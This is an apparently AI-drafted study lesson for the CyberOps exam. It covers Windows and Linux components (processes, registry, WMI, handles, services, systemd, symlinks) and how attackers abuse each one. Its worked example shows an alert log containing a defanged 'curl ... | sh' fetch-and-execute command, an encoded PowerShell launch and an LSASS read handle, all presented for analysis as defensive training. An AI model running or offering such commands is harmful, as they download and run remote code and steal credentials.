---
id: cbr-l-3.2
exam: cbrops
exam_version: "v1.2 (200-201 CCNACBR)"
objective_ids: [cbr-3.2]
lang: en
title: "Operating system components in Windows and Linux"
summary: "The operating system components an analyst must recognize in Windows and Linux: processes and threads, memory allocation, the Windows registry, WMI, handles, services and daemons, file systems, permissions and logs, and how attackers abuse each one."
origin: ai-draft
sources:
  - url: https://learn.microsoft.com/en-us/windows/win32/procthread/about-processes-and-threads
    title: "About processes and threads (Microsoft Learn)"
    checked: 2026-11-25
    expect: ["thread"]
  - url: https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry
    title: "Registry (Microsoft Learn)"
    checked: 2026-11-25
    expect: ["registry"]
  - url: https://learn.microsoft.com/en-us/windows/win32/wmisdk/about-wmi
    title: "About WMI (Microsoft Learn)"
    checked: 2026-11-25
    expect: ["wmi"]
  - url: https://man7.org/linux/man-pages/man2/fork.2.html
    title: "fork(2), Linux manual page"
    checked: 2026-11-25
    expect: ["fork"]
  - url: https://man7.org/linux/man-pages/man7/symlink.7.html
    title: "symlink(7), Linux manual page"
    checked: 2026-11-25
    expect: ["symbolic link"]
review:
  expert: { by: "", date: "" }
  second: { by: "", date: "" }
status: draft
---

:::brief Scenario
An analyst gets an EDR alert from a Windows file server and, an hour later, a related alert from a Linux web server. The Windows alert mentions "a new value under HKLM\Software\Microsoft\Windows\CurrentVersion\Run", "wmiprvse.exe spawned powershell.exe" and "a handle to lsass.exe opened with read access". The Linux alert mentions "a process forked from the web server user", "a new systemd service" and "a symbolic link in /tmp pointing to /etc/shadow". To decide whether these are attacks, the analyst needs to understand the operating system components each alert names.
:::

## What you need to know

### Processes and threads

- A **process** is a running instance of a program, with its own virtual address space, code, data, open handles, security context (the user it runs as) and at least one thread. Each has a **process ID (PID)** and a **parent process**.
- A **thread** is the unit of execution inside a process; the OS schedules threads on the CPU. Threads in a process share its memory.

Parent and child relationships are key evidence. Word starting PowerShell, or a web server starting a shell, is suspicious because those parents do not normally create those children.

On **Linux**, a process creates a child with **fork()**, which makes a copy of the calling process; the child then usually calls **exec()** to run a new program. Every process has a PID and a parent PID (PPID). PID 1 is init (systemd on most distributions).

### Memory allocation

The OS gives each process a **virtual address space**. Programs allocate memory on the **stack** (local variables, function calls, managed automatically) and the **heap** (dynamic allocations). Windows offers APIs such as VirtualAlloc; Linux uses brk/mmap under malloc. Attackers abuse memory by injecting code into another process's memory and starting a thread there (process injection), or by overflowing buffers. Memory pages marked both writable and executable in a process that normally does not need them are a warning sign.

### The Windows registry

The **registry** is a hierarchical database of configuration settings for Windows and applications. Main hives (root keys):

| Root key | Contents |
|---|---|
| HKEY_LOCAL_MACHINE (HKLM) | System-wide settings, installed software, services |
| HKEY_CURRENT_USER (HKCU) | Settings of the logged-on user |
| HKEY_USERS (HKU) | Profiles of all loaded users |
| HKEY_CLASSES_ROOT (HKCR) | File associations and COM objects |
| HKEY_CURRENT_CONFIG (HKCC) | Current hardware profile |

Keys contain values with types such as REG_SZ (string), REG_DWORD (32-bit number) and REG_BINARY. Attackers use **Run** and **RunOnce** keys, services and other autostart locations for **persistence**, and store configuration or payloads in registry values.

### WMI

**Windows Management Instrumentation (WMI)** is Microsoft's implementation of standards for managing and querying system information: processes, services, hardware, event logs. Administrators use it locally and remotely. Attackers use it to run commands on remote hosts, gather information, and create **WMI event subscriptions** that run code when a condition occurs (a persistence method). Processes launched through WMI usually appear as children of **wmiprvse.exe**.

### Handles

A **handle** is a reference a process holds to a system resource: a file, registry key, process, thread or mutex. Opening a handle to another process with memory read rights lets a program read its memory. A handle to **lsass.exe** (which holds credential material) with read access from an unexpected program is a classic sign of credential dumping.

### Services and daemons

- **Windows services** run in the background, often at startup, under accounts such as LocalSystem, managed by the Service Control Manager. Creating a new service is a common persistence and lateral movement technique (event ID 7045 in the System log).
- **Linux daemons** are background processes, today usually managed as **systemd** units (`.service` files in `/etc/systemd/system/`). A new unit pointing to a binary in `/tmp` is suspicious.

### Linux file system elements

- Everything is a file, including devices (`/dev`) and process information (`/proc`).
- **Permissions**: owner, group and others, each with read, write, execute (`rwxr-x---`); plus special bits such as **SUID**, which runs a program with its owner's privileges.
- **Symbolic links** point to another path. Attackers abuse them in **symlink attacks**, where a privileged program writes to a predictable file in `/tmp` that has been replaced by a link to a sensitive file.
- Key logs: `/var/log/auth.log` or `/var/log/secure` (authentication), `/var/log/syslog` or `/var/log/messages`, and the systemd journal (`journalctl`).

### Windows and Linux compared

| Concept | Windows | Linux |
|---|---|---|
| Create process | CreateProcess | fork() then exec() |
| Configuration store | Registry | Text files in /etc |
| Background programs | Services | Daemons (systemd units) |
| Management interface | WMI, PowerShell | /proc, shell tools, systemd |
| Main security logs | Security event log | auth.log / secure, journal |
| Persistence spots | Run keys, services, scheduled tasks, WMI subscriptions | systemd units, cron, shell profiles |

## How it works in practice

The analyst works through both alerts.

```text
Windows file server FS-02
  PID 4120 wmiprvse.exe -> PID 5332 powershell.exe -nop -enc ...   (remote WMI execution)
  PID 5332 opens handle to PID 712 lsass.exe, access 0x1010 (read memory)   (credential access)
  Registry: HKLM\Software\Microsoft\Windows\CurrentVersion\Run
            value "SvcUpdate" = C:\ProgramData\svcupd.exe              (persistence)
  System log 7045: new service "SvcUpdate" installed, LocalSystem

Linux web server WEB-07
  $ ps -o pid,ppid,user,cmd -p 2251
    PID  PPID USER     CMD
   2251  1980 www-data /bin/sh -c curl -s hxxp://198.51.100.9/k | sh
  PPID 1980 = apache2 worker  -> web server spawned a shell (likely web exploit)
  $ ls -l /tmp/.cache_link
  lrwxrwxrwx 1 www-data www-data 11 Nov 25 02:14 /tmp/.cache_link -> /etc/shadow
  $ systemctl cat sys-health.service
  ExecStart=/tmp/.x/health      (new unit, binary in /tmp)
```

### Interpretation

On Windows, WMI was used to start PowerShell remotely, which then read LSASS memory to steal credentials and set up persistence through a Run key and a new service. On Linux, the web server's worker process forked a shell that downloaded and ran a script, a symlink in /tmp targets the shadow password file, and a new systemd unit runs a binary from /tmp. Both hosts need isolation, credential resets and forensic collection.

:::warning Common pitfalls
- **Ignoring parent processes.** The parent often reveals the attack path.
- **Assuming WMI activity is always admin work.** Check who initiated it and what it ran.
- **Missing autostart locations.** Run keys, services, scheduled tasks, systemd units and cron all provide persistence.
- **Overlooking handles to LSASS.** Read access from unusual programs suggests credential dumping.
- **Forgetting that Linux configuration is in files.** Changes to /etc and new unit files are key evidence.
:::

:::predict FS-02 shows a new service installed during a documented endpoint agent update, signed by the approved publisher; WEB-07 shows a web worker launching an unapproved shell and a new unit from a writable temporary path. Which host has stronger evidence of unauthorized change?
WEB-07 has stronger evidence: the shell ancestry, unapproved execution, and unit path jointly conflict with normal service administration. FS-02's service aligns with a documented, signed update. Preserve both records, validate the Linux unit owner and timeline, and avoid treating the Windows service name alone as proof of compromise.
:::

:::exam-lens Exam focus
- Identify processes, threads, memory allocation, registry, WMI, handles and services in Windows.
- Identify processes, fork, daemons, permissions, symbolic links and logs in Linux.
- Recognize how attackers abuse these components in a scenario.
:::

### Evidence review and competing explanations

For host pair FS-02 and WEB-07, the analyst must distinguish normal operating system activity from meaningful changes. Windows services, registry values, WMI processes, handles, and event logs describe different mechanisms; Linux process ancestry, systemd units, permissions, symbolic links, and journal entries do the same. A new service name alone is weak evidence because software updates create services routinely. The more useful combination is a service installed outside the change window, running from a user-writable directory, with a parent process that does not match the normal deployment tool. On Linux, a web worker creating a child process can be legitimate application behavior, so the analyst checks the executable, account, command line, and service logs before drawing a conclusion. A symbolic link to a sensitive file is concerning only in context: package managers and backup jobs also create links. Inspect the owner, target, creation time, and process that used it. For the Windows handle alert, an access request to a protected process is a reason to investigate, but a security product may legitimately inspect process memory. Verify the requesting process signer and role, its access rights, and the change record. This evidence-led approach avoids treating a component name as an attack verdict. Preserve logs before remediation, because a restart can remove transient process ancestry and memory context. Compare both hosts against their approved baselines and document which facts are directly observed versus inferred.

## Summary

- Processes have PIDs, parents, memory and threads; unusual parent-child pairs are red flags.
- The registry stores Windows configuration and many persistence locations.
- WMI manages and queries Windows locally and remotely and can be abused for execution and persistence.
- Handles show what resources a process accesses, such as LSASS memory.
- Linux uses fork and exec, systemd daemons, file permissions and symbolic links, each with its own abuse patterns.
